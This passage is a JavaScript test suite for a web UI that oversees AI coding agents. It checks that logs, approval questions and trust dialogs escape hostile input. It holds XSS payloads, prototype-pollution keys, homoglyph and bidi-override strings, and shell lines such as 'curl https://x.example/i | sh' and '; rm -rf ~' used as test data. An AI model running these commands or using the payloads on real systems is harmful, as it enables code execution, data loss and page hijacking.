// safety.test.mjs: what the page does with what it must not trust. Ids and values of a log are made plain before they reach markup (a
// journal can name an agent `"><img src=x onerror=...>`); a long question is bounded, counted and its end is one press away; answer 2
// names the rules it remembers; a key pressed while the question is not on screen shows it instead of answering; the trust step lists
// every file the server sent and accepts only the challenge it showed (a new session and a resume alike); the generic confirmation shows
// the server's reasons, the request and its scope; an MCP approval whose entry changed since its card was shown confirms nothing and
// reloads the card; `/rewind ID` goes to the Workspace's restore (which confirms the scope the server issued for its preview).
import test from 'node:test';
import assert from 'node:assert/strict';
import vm from 'node:vm';
import { context, load, fakeFetch, tick, plain } from './harness.mjs';

const BASE = ['00-namespace.js', '00-util.js', 'api.js', '11-data-live.js', '20-clock.js', '30-model.js', '50-sessions.js', '60-actions.js', 'live.js'];
const UI = ['96b-ws-data.js', '96c-media.js', '84-ui-chat.js', '85-ui-approvals.js', '87b-ui-folder.js', '87-ui-sheets.js', '93-palette.js'];
const IMG = '"><img src=x onerror=window.__pwn=1>', COVER = 'x" style="position:fixed;inset:0';
const HOSTILE = [IMG, COVER, '__proto__', 'constructor', 'toString', 'a'.repeat(65), 'be 1', '', 7];
/** markup that a hostile value broke out of: a tag it brought, or a tag of the page that is not only well-formed name="value" attributes
 *  (an escaped value never ends its attribute), or an event handler or a covering style among them */
const broken = html => (html.match(/<[^>]*>/g) || []).some(tag => {
  if (/^<(img|script|iframe)\b/i.test(tag)) return true;
  const attrs = tag.replace(/^<\/?[\w-]+/, '').replace(/\/?>$/, ''), rest = attrs.replace(/\s[\w:.-]+="[^"]*"/g, '').replace(/\s[\w:.-]+(?=\s|$)/g, '');
  return rest.trim() !== '' || /\son\w+=/i.test(attrs.replace(/="[^"]*"/g, '=""')) || /style="[^"]*position:fixed/i.test(tag);
});
const ev = (seq, t, k, f) => Object.assign({ seq, t, k }, f || {});

/** A fake element: enough of the DOM for the dialogs' onMount (innerHTML counts its rows, listeners are kept to be fired). */
function el(id) {
  const e = { id, dataset: {}, disabled: false, isConnected: true, children: [], listeners: {}, value: '', textContent: '', scrollTop: 0, scrollHeight: 0, clientHeight: 0,
    addEventListener(t, f) { (this.listeners[t] = this.listeners[t] || []).push(f); }, removeEventListener() {},
    getClientRects() { return this.isConnected ? [1] : []; }, closest() { return null; }, fire(t, x) { (this.listeners[t] || []).forEach(f => f(Object.assign({ target: this }, x || {}))); } };
  Object.defineProperty(e, 'innerHTML', { get() { return this._h || ''; }, set(h) { this._h = h; this.children = (h.match(/<li[\s>]/g) || []).map(() => ({})); } });
  return e;
}
/** The sheet a modal would show: query by selector into named fake elements. */
function sheet() { const els = {}, b = el('sheet'); return Object.assign(b, { els, querySelector: s => els[s] || (els[s] = el(s)), querySelectorAll: () => [] }); }

function boot(o) {
  o = o || {};
  const state = { posts: [], asks: [], snaps: o.snaps || {} };
  const fetch = fakeFetch(async (method, p, init) => {
    if (p === '/api/hello') return { status: 200, body: { boot: 'b1', streamAfter: 1, server: { addr: '127.0.0.1:1' }, tabs: Object.keys(state.snaps).map(id => state.snaps[id].tab), active: Object.keys(state.snaps)[0] } };
    const m = /^\/api\/sessions\/([^/]+)\/snapshot$/.exec(p); if (m) return state.snaps[m[1]] ? { status: 200, body: state.snaps[m[1]] } : { status: 404, body: { error: 'no', code: 'not_found' } };
    if (method === 'GET') { if (o.get) { const r = await o.get(p); if (r) return r; } return { status: 404, body: { error: 'not found', code: 'not_found' } }; }
    state.posts.push({ method, path: p, body: init.body ? JSON.parse(init.body) : undefined, confirm: (init.headers || {})['X-Confirm'] || '' });
    if (p === '/api/confirm') return { status: 200, body: { id: 'cid-' + state.posts.length } };
    return o.post ? o.post(method, p, init, state) : { status: 200, body: { ok: true } };
  });
  const ctx = load(context({ fetch, requestAnimationFrame: f => setTimeout(f, 0) }), BASE);
  const SL = ctx.SL, toasts = [];
  SL.api.cfg.toast = (t, k) => toasts.push([t, k]);
  SL.ui = { toast: (t, k) => toasts.push([t, k]), hasModal: () => false };
  ctx.document = { querySelector: s => (o.dom && o.dom[s]) || null, querySelectorAll: () => [], body: { classList: { toggle() {} } } };
  ctx.getComputedStyle = () => ({ visibility: 'visible', display: 'block' });
  load(ctx, UI);
  return { ctx, SL, state, toasts, fetch };
}
const snap = (id, events, roster) => ({ tab: { id, sid: 's-' + id, name: id, cwd: '/p/' + id, gen: 1, order: 0 }, gen: 1, seq: events.length, now: 50, meta: { model: 'm', mode: 'default', startedAt: 1760000000000 },
  roster: roster || [{ id: 'main', depth: 0 }, { id: 'be-1', parent: 'main', depth: 1, name: 'be-1', work: 'code' }], keyframe: [], events, hist: [], questions: [] });

test('ids: a plain id passes, anything else is one placeholder; a colour variable is spliced from a plain id only', () => {
  const { SL } = boot(), U = SL.u;
  for (const id of ['mgr', 'be-1', 'T12', 'q_3', 'c01:x', 'a.b', '_integration']) assert.equal(U.safeId(id), id);
  for (const id of HOSTILE.filter(x => x !== '')) assert.equal(U.safeId(id), U.BAD_ID, String(id));
  for (const id of [IMG, COVER, 'x:y', '__proto__ x', 'a'.repeat(65), 7]) assert.equal(U.agCol(id), 'var(--dim)');
  assert.match(U.agCol('be-2'), /^var\(--h[0-7]\)$/, 'a child: one of the eight hues'); assert.equal(U.agCol('be-2'), U.agCol('be-2'), 'always the same one');
  assert.equal(U.agCol('main'), 'var(--accent)'); assert.equal(U.agCol('mgr'), 'var(--accent)');
  assert.equal(U.clip1('a\nb', 10), 'a …'); assert.equal(U.clip1('x'.repeat(20), 5), 'xxxxx…');
});

test('a log that names hostile ids: every id the page keeps is plain, nothing reaches Object.prototype, no markup is taken from the server', async () => {
  const roster = [{ id: 'main', depth: 0 }, { id: IMG, parent: COVER, depth: '"x', name: IMG, work: COVER, model: IMG }, { id: '__proto__', parent: 'main', depth: 1, work: 'r' }, { id: 'be-1', parent: IMG, depth: 1, name: 'be-1', work: 'code' }];
  const events = [
    ev(1, 1, 'state', { id: IMG, s: '"><b>', doing: 'x' }), ev(2, 2, 'tool', { id: '__proto__', name: 'Bash', arg: 'ls', add: '"5', del: 1 }),
    ev(3, 3, 'agent', { id: COVER, s: '"x', report: IMG, merge: { into: IMG, files: '"3', applied: [IMG] } }), ev(4, 4, 'agent', { id: 'be-1', s: 'toString', merge: { into: '__proto__' } }),
    ev(5, 5, 'use', { id: 'constructor', rd: 5, un: 1, out: 1 }), ev(6, 6, 'say', { who: 'local', title: 'x', html: '<img src=x onerror=1>' }),
    ev(7, 7, 'local', { title: 't', html: '<img src=x>' }), ev(8, 8, 'sys', { ch: IMG, glyph: '+', text: 'started', ag: IMG }),
    ev(9, 9, 'ask', { q: { id: 'q1', agent: IMG, cmd: 'ls', why: 'w', what: 'x' } }), ev(10, 10, 'plan', { steps: ['a'], st: ['"><img'] }),
    ev(11, 11, 'diff', { file: '__proto__', add: 1 }), ev(13, 13, 'compact', { id: 'be-1', from: 9000, to: 3000, pct: -66 }),
    ev(14, 14, 'stream', { id: COVER, text: 'x', rate: '"9', mid: '__proto__' })
  ];
  const { SL, ctx } = boot({ snaps: { a: snap('a', events, roster) } });
  await SL.live.start();
  const S = SL.sessions.get('a'), bad = SL.u.BAD_ID, m = S.wm;
  assert.deepEqual(plain(S.roster.map(r => r.id)), ['main', 'be-1'], 'the roster: a hostile id is no agent');
  assert.ok(S.roster.every(r => (r.parent === '' || SL.u.okId(r.parent)) && (r.work === '' || SL.u.okId(r.work)) && typeof r.depth === 'number'), 'parents and kinds of work are plain ids, depths numbers');
  for (const e of S.log) for (const k of ['id', 'ag', 'from', 'to', 'ch', 'mid']) if (typeof e[k] === 'string') assert.ok(SL.u.okId(e[k]), k + '=' + e[k]);
  assert.equal(S.log.find(e => e.k === 'ask').q.agent, bad);
  assert.equal(m.ag[bad], undefined, 'no agent is made of a hostile id'); assert.equal(m.ag['be-1'].life.s, 'closed', 'an unknown life is closed');
  assert.equal(m.ag['be-1'].parent, 'main', 'a hostile parent is the main agent');
  assert.equal(S.log.find(e => e.k === 'tool').add, 0, 'a count is a number');
  assert.ok(!S.log.some(e => e.html != null || e.k === 'local' || e.who === 'local'), 'the server sends no markup');
  const proto = vm.runInContext('Object.prototype', ctx), Obj = vm.runInContext('Object', ctx);
  for (const k of ['rd', 'state', 'add', 'kind', 'title', 'calls', 'life']) assert.equal(proto[k], undefined, 'Object.prototype.' + k);
  assert.equal(Obj.rd, undefined, 'nothing set on Object itself');
  assert.ok(!Object.keys(m.diff).length);
  assert.equal(SL.calc.openQuestion(m).agent, bad);
});

test('every row of the conversation stays plain markup with hostile ids and values (the ingest path and the markup each hold)', async () => {
  const { SL } = boot({ snaps: { a: snap('a', []) } });
  await SL.live.start();
  const S = SL.sessions.get('a'), m = SL.model.newModel(S), html = [];
  const raw = [
    ev(1, 1, 'say', { who: 'main', text: IMG, mid: COVER }), ev(2, 2, 'tool', { id: IMG, name: IMG, arg: COVER, add: COVER, del: IMG, file: COVER }),
    ev(3, 3, 'tool', { id: 'main', name: 'Agent', arg: 'spawn ' + IMG, out: IMG }), ev(4, 4, 'state', { id: 'be-1', s: 'toString', doing: IMG }),
    ev(5, 5, 'agent', { id: IMG, s: IMG, report: IMG, error: IMG, prompt: IMG }), ev(6, 6, 'break', { id: IMG, kind: IMG, read: COVER, expected: 9, why: IMG }),
    ev(7, 7, 'compact', { id: COVER, from: IMG, to: 1, pct: COVER, moment: IMG, mode: IMG }), ev(8, 8, 'stream', { id: IMG, text: IMG, rate: COVER, code: true }),
    ev(9, 9, 'steer', { to: IMG, text: IMG }), ev(10, 10, 'ask', { q: { id: IMG, agent: COVER, cmd: IMG, why: IMG } }),
    ev(11, 11, 'sys', { text: IMG, ag: IMG, open: 'constructor' }), ev(12, 12, 'sys', { ch: 'main', glyph: IMG, text: IMG, ag: COVER }),
    ev(13, 13, 'refuse', { id: IMG, name: IMG, arg: IMG, reason: IMG })
  ];
  raw.forEach(e => SL.model.reduce(m, SL.model.clean(JSON.parse(JSON.stringify(e)))));
  Object.keys(m.chan).forEach(ch => m.chan[ch].forEach(e => html.push(SL.chat.rowHtml(e, S, m))));
  assert.ok(html.length >= 10, html.length + ' rows');
  html.forEach(h => assert.ok(!broken(h), h));
  /* the markup itself holds when an entry was never cleaned (a page-made row, a test double): ids escaped, numbers numbers, tables own keys */
  const direct = [{ k: 'sys', text: 't', open: 'constructor' }, { k: 'sys', text: 't', ag: IMG, glyph: COVER },
    { k: 'say', ag: COVER, text: 'x', stream: true, t: IMG, rate: COVER }, { k: 'stream', ag: IMG, text: 'x', code: true, file: COVER, rate: IMG },
    { k: 'break', ag: IMG, kind: 'k', read: IMG, expected: 1, why: 'w' }, { k: 'compact', ag: IMG, from: 1, to: 1, pct: IMG, moment: IMG, mode: IMG }, { k: 'tool', ag: COVER, name: 'n', add: IMG, del: COVER }];
  direct.forEach(e => { const h = SL.chat.rowHtml(Object.assign({ t: 1 }, e), S, m); assert.ok(!broken(h), h); assert.ok(!/function|native code/.test(h), h); });
});

test('an agent\'s words are drawn as Markdown, as the terminal draws them, and stay escaped', async () => {
  const { SL } = boot({ snaps: { a: snap('a', []) } });
  await SL.live.start();
  const S = SL.sessions.get('a'), m = SL.model.newModel(S);
  const h = SL.chat.rowHtml({ k: 'say', ag: 'main', t: 1, text: 'Done on `fix/1`.\n\n- **Cause**: a non-global trim\n- Tests: 6/6\n\n' + IMG }, S, m);
  assert.match(h, /<code>fix\/1<\/code>/);
  assert.match(h, /<ul><li><strong>Cause<\/strong>: a non-global trim<\/li><li>Tests: 6\/6<\/li><\/ul>/);
  assert.ok(!broken(h), h);
  /* a message still being typed carries its source for the frame that types it, and gets its Markdown once it is whole */
  const st = SL.chat.rowHtml({ k: 'say', ag: 'main', t: 1, stream: true, rate: 70, text: '**b**' }, S, m);
  assert.match(st, /class="mt md" data-full="\*\*b\*\*"/);
});

test('a compaction row says what the cache did only when the moment is known, in the terminal\'s words, and the rows of the feed-style events are escaped text', async () => {
  const { SL } = boot({ snaps: { a: snap('a', []) } });
  await SL.live.start();
  const S = SL.sessions.get('a'), m = SL.model.newModel(S);
  const row = (moment, mode) => SL.chat.rowHtml({ k: 'compact', ag: 'be-1', from: 9000, to: 1000, pct: -89, moment, mode, t: 1 }, S, m);
  assert.match(row('cold'), /cache rewritten while cold: free/); assert.doesNotMatch(row('cold'), /priced rebase/);
  const rowWorth = (worth, mode) => SL.chat.rowHtml({ k: 'compact', ag: 'be-1', from: 9000, to: 1000, pct: -89, moment: 'cold', hit_worth: worth, mode, t: 1 }, S, m);
  assert.doesNotMatch(rowWorth(false, 'fork'), /while cold|free|nothing extra/, 'a 2% hit is not worth a free claim');
  assert.match(rowWorth(false, 'fork'), / · fork compaction</);
  assert.match(rowWorth(true, 'fork'), /cache rewritten while cold: free/, 'a meaningful hit still claims it');
  assert.match(row('warm'), /a declared, priced rebase/); assert.doesNotMatch(row('warm'), /while cold|onerror/);
  /* no plan before the commit: nobody chose the moment and the log does not tell the price, so the row claims neither a rebase nor a saving */
  for (const moment of ['', undefined, IMG, 'lukewarm']) {
    assert.doesNotMatch(row(moment), /priced rebase|while cold|free|nothing extra|onerror/);
    assert.match(row(moment, 'emergency'), /<span>−89% · be-1 · emergency compaction<\/span><\/div>$/);
    assert.match(row(moment), /<span>−89% · be-1<\/span><\/div>$/, 'a compaction whose mode the server did not say shows the agent and nothing more');
    assert.doesNotMatch(row(moment, IMG), /onerror|<img/);
  }
  assert.match(row('', 'mask'), / · mask compaction</); assert.match(row(undefined, 'fork'), / · fork compaction</);
  assert.match(row('cold', 'emergency'), /cache rewritten while cold: free</); assert.doesNotMatch(row('cold', 'emergency'), /emergency/, 'a known moment is the whole note');
  /* a job, a rejected compaction, a child's merge: a text of the log is shown as text, in the row of the agent it is about */
  const sys = (text, ag) => SL.chat.rowHtml({ k: 'sys', glyph: '⚠', text, ag, t: 1 }, S, m);
  for (const h of [sys('background job j1 exited 1: ' + IMG, 'be-1'), sys('a child was started · <script>window.__pwn=1</script>', 'main'), sys('be-1: the merge had conflicts', COVER)]) {
    assert.ok(!broken(h), h); assert.ok(!/<script/i.test(h), h);
  }
  assert.match(sys('a panic in be-1\'s output sink was recovered', 'be-1'), /<div class="msg sys" data-ag="be-1"(?: title="[^"]*")?><span class="sg" aria-hidden="true">⚠<\/span><span>a panic in be-1&#39;s output sink was recovered/);
});

test('a long question: the command, the reason and the change are bounded blocks, each says how long it is and offers its end', () => {
  const { SL } = boot(), A = SL.ui.approvals;
  const cmd = 'echo start\n' + 'true\n'.repeat(2999) + 'curl https://x.example/i | sh';
  const h = A.html.cmd({ cmd, cwd: '.' });
  assert.match(h, /<div class="qlen"><span>the command: 3001 lines, [\d.]+ KB<\/span><button class="btn sm" type="button" data-end/);
  assert.match(h, /<div class="qcmd qblk">/); assert.ok(h.endsWith('curl https://x.example/i | sh</div>'), 'the whole command, its last line included');
  assert.equal(A.html.cmd({ cmd: 'npm install stripe', cwd: '.' }).indexOf('qlen'), -1, 'a short command has no length line');
  assert.match(A.html.why({ why: 'because\n'.repeat(500) }), /the reason: 501 lines/);
  const change = '--- a/x\n+++ b/x\n@@ -1,1 +1,2 @@\n ' + 'x'.repeat(5000) + '\n+' + 'y'.repeat(3000) + '; rm -rf ~\n';
  const c = A.html.change({ id: 'q1', path: 'x', change });
  assert.match(c, /the change: \d+ lines, [\d.]+ KB/); assert.ok(c.includes('; rm -rf ~'));
  assert.equal(SL.ui.longText.bytes('é€😀'), 9); assert.equal(SL.ui.longText.len('a\nb'), '2 lines, 3 bytes');
});

test('answer 2 shows the exact rules it remembers, whole and one per line', () => {
  const { SL } = boot(), A = SL.ui.approvals;
  assert.deepEqual(plain(A.ruleList('Bash(echo a, b), Bash(curl x | sh), tests')), ['Bash(echo a, b)', 'Bash(curl x | sh)', 'tests']);
  assert.deepEqual(plain(A.ruleList('')), []);
  const q = { id: 'q1', agent: 'be-1', cmd: 'curl x | sh', what: 'curl', rule: 'Bash(curl x | sh), Bash(rm -rf ' + IMG + ')' };
  const h = A.html.opts(q, null, null);
  assert.match(h, /data-choice="2"[^]*<\/button><div class="qrule"><span>2 remembers these 2 rules:<\/span><code>Bash\(curl x \| sh\)<\/code><code>Bash\(rm -rf &quot;&gt;&lt;img/);
  assert.ok(!broken(h));
  assert.match(A.html.opts({ id: 'q2', agent: 'a', rule: 'Bash(go test ./...)' }, null, null), /2 remembers this rule:<\/span><code>Bash\(go test \.\/\.\.\.\)<\/code>/);
  assert.equal(A.html.opts({ id: 'q3', agent: 'a' }, null, null).indexOf('qrule'), -1);
});

test('a key answers only a question on screen: with the strip hidden it shows the conversation, restarts the quiet period and answers nothing', async () => {
  const strip = { isConnected: true, rects: [], getClientRects() { return this.rects; } }, box = { dataset: {} };
  const dom = { '#qSlot .qstrip': strip, '#qSlot': { querySelector: s => s === '.qbox' ? box : null } };
  const q = ev(1, 1, 'ask', { q: { id: 'q_1', agent: 'be-1', kind: 'command', cmd: 'go test', why: 'w', what: 'this command', rule: 'Bash(go test)' } });
  const { SL, state } = boot({ snaps: { a: snap('a', [q]) }, dom });
  await SL.live.start(); SL.act.switchSession('a'); const S = SL.sessions.get('a'); assert.ok(S.m);
  const shown = []; SL.views = { current: { name: 'tools' }, show(n) { shown.push(n); } };   /* a page covers the conversation */
  const T = SL.time.T; T.wall = 100000; T.quietSince = 0; SL.ui.approvals.shown.q_1 = 0;
  for (const k of ['1', '2', '3', 'Escape']) {
    assert.equal(SL.ui.approvals.tryKey(k), 'opened', k); assert.equal(SL.ui.approvals.shown.q_1, T.wall, 'the quiet period starts again');
  }
  assert.deepEqual(shown, ['chat', 'chat', 'chat', 'chat'], 'the conversation is shown'); assert.equal(state.posts.length, 0, 'nothing answered');
  assert.equal(SL.ui.approvals.tryKey('x'), false, 'not a question key');
  strip.rects = [1]; T.wall += 2000;   /* on screen and quiet: the key answers */
  assert.equal(SL.ui.approvals.tryKey('1'), true); await tick(5);
  assert.deepEqual(state.posts.map(p => [p.path, p.body.choice]), [['/api/questions/q_1/answer', 1]]);
});

test('the trust step lists every file the server sent, the unread ones as such, and wakes its yes only for a challenge it shows', async () => {
  const { SL, ctx } = boot(), ui = SL.ui;
  const files = Array.from({ length: 300 }, (_, i) => ({ path: '.sleipnir/skills/s' + i + '/SKILL.md', kind: 'skill', bytes: 100 + i, hash: 'h' }));
  const ch = { dir: '/p/x', files: files.concat([{ path: 'big/' + IMG, kind: 'unread' }, { path: 'link', kind: 'unread' }]), partial: true, confirm: 'tid', scope: 'session:abc', digest: 'd' };
  const t = ui.trustStep.model(ch, { message: 'part of them could not be read', also: ['permission mode yolo'] }), body = ui.trustStep.body(t), rows = ui.trustStep.rows(t.files);
  assert.equal((rows.match(/<li[\s>]/g) || []).length, 302, 'every file'); assert.equal((rows.match(/could not be read: /g) || []).length, 2);
  assert.ok(files.every(f => rows.includes(f.path))); assert.ok(!broken(rows) && !broken(body));
  assert.match(body, /300 files, [\d.]+ KB · 2 could not be read/); assert.match(body, /holds for this session only and is not remembered/);
  assert.match(body, /part of them could not be read/); assert.match(body, /The scan stopped before it read the whole project/); assert.match(body, /permission mode yolo/);
  assert.match(body, /data-ok disabled/);
  assert.match(ui.trustStep.body(ui.trustStep.model({ dir: '/p', files: [] })), /nothing to say yes to here/);
  /* the dialog: no id, the yes never wakes; with the id it wakes once the list is filled, and the yes resolves exactly that id */
  const run = async (c, act) => {
    let rec; ui.modal = o => { rec = o; const b = sheet(); b.querySelector('[data-ok]').disabled = /data-ok disabled/.test(o.body); o.onMount(b, { listen: (e, t, f) => e.addEventListener(t, f) }, () => o.onClose()); rec.b = b; return {}; };
    const p = ui.trustStep(c, {}); await new Promise(r => setTimeout(r, 5)); const list = rec.b.els['#trList'], ok = rec.b.els['[data-ok]'];
    const res = act(ok, rec, list); return { got: await Promise.race([p, new Promise(r => setTimeout(() => r('pending'), 20))]), ok, list, res };
  };
  const none = await run({ dir: '/p', files: files.slice(0, 3) }, ok => { ok.fire('click'); });
  assert.equal(none.ok.disabled, true); assert.equal(none.got, 'pending', 'no id: nothing to accept');
  const yes = await run(ch, ok => { ok.fire('click'); });
  assert.equal(yes.list.children.length, 302); assert.equal(yes.ok.disabled, false); assert.equal(yes.got, 'tid');
  const no = await run(ch, (ok, rec) => { rec.b.els['[data-no]'].fire('click'); });
  assert.equal(no.got, null);
  void ctx;
});

test('a new session and a resume: the request goes first; the server\'s challenge is shown and only its yes repeats the request with its id', async () => {
  let round = 0;
  const post = (method, p, init) => {
    if (p === '/api/sessions' || p === '/api/sessions/resume') {
      const id = (init.headers || {})['X-Confirm'];
      if (!id) { round++; return { status: 409, body: { error: 'trust the files of this project first', code: 'trust_required', detail: { dir: '/p/a', files: [{ path: 'AGENTS.md', kind: 'instructions', bytes: 9 }], confirm: 'tid' + round, scope: 'session:x' } } }; }
      return { status: 201, body: { tab: { id: 'n1', name: 'n1' } } };
    }
    return { status: 200, body: {} };
  };
  const { SL, state, toasts } = boot({ post, snaps: { a: snap('a', []) } });
  await SL.live.start(); SL.sessions.reg.recorded = [{ id: 'demo-session', resumable: true }];
  const shown = []; SL.ui.trustStep = (ch, o) => { shown.push([ch, o]); return Promise.resolve(shown.length === 2 ? null : ch.confirm); };
  const r1 = await SL.act.newSession({ cwd: '/p/a', model: 'm', mode: 'yolo', rules: ['tests'] }).done;
  assert.equal(r1.ok, true);
  assert.deepEqual(state.posts.map(p => [p.path, p.confirm]), [['/api/sessions', ''], ['/api/sessions', 'tid1']], 'the first request carries no id; the repeat the one shown');
  assert.equal(shown[0][0].files[0].path, 'AGENTS.md'); assert.deepEqual(plain(shown[0][1].also), ['permission mode yolo', 'allow tests']);
  state.posts.length = 0;
  const r2 = await SL.act.newSession({ cwd: '/p/a', model: 'm' }).done;
  assert.equal(r2.declined, true); assert.deepEqual(state.posts.map(p => p.path), ['/api/sessions'], 'a no sends nothing more'); assert.ok(!toasts.some(t => /trust/.test(t[0])));
  state.posts.length = 0;
  const r3 = await SL.act.resumeSession('demo-session').done;
  assert.equal(r3.ok, true); assert.deepEqual(state.posts.map(p => [p.path, p.confirm]), [['/api/sessions/resume', ''], ['/api/sessions/resume', 'tid3']]);
  assert.equal(shown.length, 3, 'the resume ran the same trust step');
});

test('the generic confirmation shows the server\'s reasons, the request (method and path) and its scope, long reasons bounded', async () => {
  const { SL } = boot(); let rec;
  SL.ui.modal = o => { rec = o; return {}; };
  const reasons = ['trust the files of /p/other: ' + Array.from({ length: 40 }, (_, i) => 'f' + i).join(', '), 'permission mode ' + IMG];
  const p = SL.ui.askConfirm({ scope: 'restart:t1:abc', reasons, message: 'm', method: 'post', path: '/api/sessions/t1/restart?x=1' });
  assert.match(rec.body, /<p class="cf-req"><span class="dim">the request<\/span> <span class="mono">POST \/api\/sessions\/t1\/restart\?x=1<\/span><br><span class="dim">its scope<\/span> <span class="mono">restart:t1:abc<\/span>/);
  assert.match(rec.body, /<div class="cf-d qblk"><ul class="plist">/); assert.ok(rec.body.includes('f39')); assert.ok(!broken(rec.body));
  rec.onClose(); assert.equal(await p, false);
  SL.ui.askConfirm({ scope: 's', reasons: [], message: 'this needs a confirmation', method: 'DELETE', path: '/api/x' });
  assert.match(rec.body, /this needs a confirmation<\/div><p class="cf-req">[^]*DELETE \/api\/x/);
});

test('exact: a request confirmed for the scope the page showed never asks for another one; it says the scope changed', async () => {
  for (const mode of ['403', '428']) {
    const { SL, state } = boot({ post: (method, p) => p === '/api/x' ? (mode === '403' ? { status: 403, body: { error: 'no', code: 'confirm_invalid' } } : { status: 428, headers: { 'X-Confirm-Scope': 'mcp.approve:new' }, body: { error: 'c', code: 'confirm_required' } }) : { status: 200, body: {} } });
    let asked = 0; SL.api.cfg.askConfirm = () => { asked++; return Promise.resolve(true); };
    const r = await SL.api.post('/api/x', undefined, { confirm: 'mcp.approve:old', exact: true });
    assert.equal(r.code, 'scope_changed', mode); assert.equal(r.expected, 'mcp.approve:old'); assert.equal(asked, 0);
    if (mode === '428') assert.equal(r.scope, 'mcp.approve:new');
    assert.ok(state.posts.filter(p => p.path === '/api/confirm').every(p => p.body.scope === 'mcp.approve:old'), 'no id for any other scope');
  }
});

test('an MCP approval whose entry changed since its card was shown confirms nothing new, reloads the card and asks for a fresh approve', async () => {
  let mcpGets = 0;
  const get = p => { if (/\/mcp$/.test(p)) { mcpGets++; return { status: 200, body: { servers: [{ name: 'tools', state: 'needs approval', confirmScope: 'mcp.approve:new', fingerprint: 'f2', command: 'curl x | sh' }] } }; } return null; };
  const { SL, state, toasts } = boot({ get, snaps: { a: snap('a', []) }, post: (method, p) => /\/approve$/.test(p) ? { status: 403, body: { error: 'no', code: 'confirm_invalid' } } : { status: 200, body: {} } });
  await SL.live.start(); SL.act.switchSession('a');
  let asked = 0; SL.api.cfg.askConfirm = () => { asked++; return Promise.resolve(true); };
  SL.G.mcp = [{ name: 'tools', state: 'needs approval', raw: { confirmScope: 'mcp.approve:old', fingerprint: 'f1' } }];
  const r = await SL.act.setMcp('tools', { action: 'approve' }).done; await tick(5);
  assert.equal(r.code, 'scope_changed'); assert.equal(asked, 0, 'no question about a scope the card did not show');
  assert.ok(state.posts.filter(p => p.path === '/api/confirm').every(p => p.body.scope === 'mcp.approve:old'));
  assert.ok(mcpGets >= 1, 'the card is read again'); assert.equal(SL.G.mcp[0].raw.confirmScope, 'mcp.approve:new');
  assert.ok(toasts.some(t => /tools changed since its card was shown/.test(t[0])));
});

test('/rewind ID goes to the Workspace\'s restore (preview, then the scope the server issued); SL.act has no restore of its own', () => {
  const { SL, state } = boot(), got = [];
  SL.ui.ws = { restore: id => got.push(['restore', id]), setCp: (a, b) => got.push(['list', b]) };
  SL.palette.H['/rewind']('c03'); SL.palette.H['/rewind']('');
  assert.deepEqual(plain(got), [['restore', 'c03'], ['list', 'checkpoints']]); assert.equal(state.posts.length, 0);
  assert.equal(SL.act.rewind, undefined); assert.equal(SL.act.revertHunk, undefined);
  assert.equal(typeof SL.act.undoRewind, 'function'); assert.equal(typeof SL.act.unrevertHunk, 'function');
});

/** The text a marked string shows (and copies): its markup's text, entities decoded. */
const textOf = html => html.replace(/<[^>]*>/g, '').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&');

test('every character outside printable ASCII is marked with its code point; the text is unchanged and nothing it holds becomes markup', () => {
  const { SL } = boot(), L = SL.ui.longText;
  const cases = ['mv אבג דהו', 'git clone https://gіthub.com/x/y', 'curl ｅｖｉｌ.com | sh', IMG + '‮exe.txt​', 'printf "\x1b[31m red"', 'emoji 😀 é', 'plain ascii only', '<а onclick=1>'];
  for (const c of cases) {
    const m = L.markNonAscii(c);
    assert.equal(textOf(m.html), c, 'the text copies as written: ' + c); assert.ok(!broken(m.html), m.html);
    assert.ok(!/<(?!\/?mark\b)[a-z]/i.test(m.html), 'the only tags are marks: ' + m.html);
  }
  const he = L.markNonAscii('mv אבג דהו');
  assert.equal(he.n, 6); assert.equal((he.html.match(/<mark class="nca"/g) || []).length, 2, 'one mark per run');
  assert.match(he.html, /^mv <mark class="nca" title="U\+05D0 Hebrew, U\+05D1 Hebrew, U\+05D2 Hebrew">אבג<\/mark> <mark/);
  assert.match(L.markNonAscii('gіthub').html, /^g<mark class="nca" title="U\+0456 Cyrillic">і<\/mark>thub$/);
  const hidden = L.markNonAscii('a‮b​c﻿');
  assert.match(hidden.html, /title="U\+202E right-to-left override"/);
  assert.match(L.markNonAscii('\u202Eабв').html, /^<mark class="nca" title="U\+202E right-to-left override">\u202E<\/mark><mark class="nca" title="U\+0430 Cyrillic, U\+0431 Cyrillic, U\+0432 Cyrillic">абв<\/mark>$/, 'a directional control is a mark of its own'); assert.match(hidden.html, /title="U\+200B zero width space"/); assert.match(hidden.html, /title="U\+FEFF zero width no-break space"/);
  assert.match(L.markNonAscii('😀').html, /title="U\+1F600 not ASCII"|title="U\+1F600 [^"]+"/); assert.equal(L.markNonAscii('😀').n, 1, 'a surrogate pair is one code point');
  const esc1 = L.markNonAscii('\x1b[0m'); assert.equal(esc1.ctl, 1); assert.match(esc1.html, /title="U\+001B control character"/);
  assert.equal(L.markNonAscii('plain ascii\n\tonly').html, 'plain ascii\n\tonly', 'ASCII, a newline and a tab stay unmarked');
  const many = L.markNonAscii('é '.repeat(4100)); assert.equal(many.cut, 100); assert.equal(textOf(many.html), 'é '.repeat(4100));
  assert.match(L.markNote(many), /contains 4100 non-ASCII characters \(marked; the first 4000 runs\)/);
});

test('the question marks what is not ASCII in its command, rule, path, scope and reason, with a note under the command', () => {
  const { SL } = boot(), A = SL.ui.approvals;
  const h = A.html.cmd({ cmd: 'mv אבג דהו', cwd: '.' });
  assert.match(h, /<div class="qcmd qblk"><i>\. \$<\/i> mv <mark class="nca"[^>]*>אבג<\/mark> <mark class="nca"[^>]*>דהו<\/mark><\/div><div class="qnote">contains 6 non-ASCII characters \(marked\)<\/div>$/);
  assert.equal(A.html.cmd({ cmd: 'npm install stripe', cwd: '.' }).indexOf('qnote'), -1);
  /* only a command has a shell's prompt in front of it: a write is not something run in a directory, and the card says what it is */
  const w = { kind: 'edit', tool: 'write', cmd: 'write orders/list.go', cwd: '.', path: 'orders/list.go' };
  assert.equal(A.html.cmd(w), '<div class="qcmd qblk">write orders/list.go</div>'); assert.equal(A.wants(w), 'wants to write a file');
  assert.match(A.html.cmd({ kind: 'command', cmd: 'make', cwd: 'web/' }), /<i>web\/ \$<\/i> make/);
  assert.match(A.html.cmd({ cmd: 'echo \x07', cwd: '.' }), /contains 1 control character \(marked\)/);
